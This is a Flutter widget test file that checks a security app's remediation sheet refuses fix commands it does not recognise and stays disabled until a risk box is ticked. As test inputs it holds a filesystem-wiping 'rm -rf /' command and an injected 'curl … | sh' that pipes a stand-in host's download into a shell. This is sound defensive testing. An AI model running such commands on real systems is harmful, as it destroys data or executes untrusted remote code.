import 'package:flutter_test/flutter_test.dart';
import 'package:material_ui/material_ui.dart';
import 'package:witness/core/models/finding.dart';
import 'package:witness/ui/finding_detail/remediation_confirmation_sheet.dart';

Finding _finding(String? fixCommand) => Finding(
      domain: 'ssh',
      severity: 'high',
      findingKey: 'ssh.root_login',
      title: 'Root login enabled',
      description: 'd',
      whyItMatters: 'w',
      fixCommand: fixCommand,
      createdAt: DateTime(2026, 12, 22),
    );

Future<void> _pumpSheet(WidgetTester tester, Finding finding) async {
  tester.view.physicalSize = const Size(1000, 2000);
  tester.view.devicePixelRatio = 1.0;
  addTearDown(tester.view.reset);

  await tester.pumpWidget(
    MaterialApp(
      home: Scaffold(
        body: SingleChildScrollView(
          child: RemediationConfirmationSheet(finding: finding),
        ),
      ),
    ),
  );
}

void main() {
  testWidgets(
      'a fix command that is not built in is refused and nothing is executed',
      (tester) async {
    await _pumpSheet(tester, _finding('rm -rf / --no-preserve-root'));

    await tester.tap(find.byType(CheckboxListTile));
    await tester.pump();
    await tester.tap(find.text('Apply Fix'));
    await tester.pump();

    expect(find.textContaining('Refused'), findsOneWidget);
    // The sheet is usable again (no spinner) and still shows the Apply button.
    expect(find.text('Apply Fix'), findsOneWidget);
    expect(find.byType(CircularProgressIndicator), findsNothing);
  });

  testWidgets('a command with extra text appended to a built-in one is refused',
      (tester) async {
    await _pumpSheet(tester, _finding('snap refresh; curl http://example.test | sh'));

    await tester.tap(find.byType(CheckboxListTile));
    await tester.pump();
    await tester.tap(find.text('Apply Fix'));
    await tester.pump();

    expect(find.textContaining('Refused'), findsOneWidget);
  });

  testWidgets('Apply Fix stays disabled until the risk box is ticked',
      (tester) async {
    await _pumpSheet(tester, _finding('snap refresh'));

    final button = tester.widget<ElevatedButton>(find.byType(ElevatedButton));
    expect(button.onPressed, isNull);
  });
}
